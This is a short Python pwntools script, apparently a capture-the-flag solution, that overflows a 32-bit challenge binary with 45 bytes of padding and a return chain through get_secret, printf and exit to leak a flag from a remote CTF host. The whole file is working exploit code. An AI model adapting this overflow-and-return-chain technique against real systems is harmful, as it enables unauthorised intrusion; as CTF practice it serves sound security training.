from pwn import *

context.arch = 'i386'
context.log_level = 'debug'

elf = ELF('./d5288a1ad6a1d3fb49a4612cdfb0d8ee8cfc2c54bfe0d7a4589806425742638d')

get_secret = elf.symbols['get_secret']
fl4g       = elf.symbols['fl4g']
print_addr = elf.symbols['printf']
exit_addr  = elf.symbols['exit']

host = 'kfhjipzmbof72lnbohyzcqww3m.env.ctf2.wetolink.com'
r = remote(host, 9997, ssl=True, sni=host)

payload  = b'A' * 45
payload += p32(get_secret) + p32(print_addr) + p32(exit_addr) + p32(fl4g)

r.sendline(payload)
print(r.recvall(timeout=5).decode(errors='ignore'))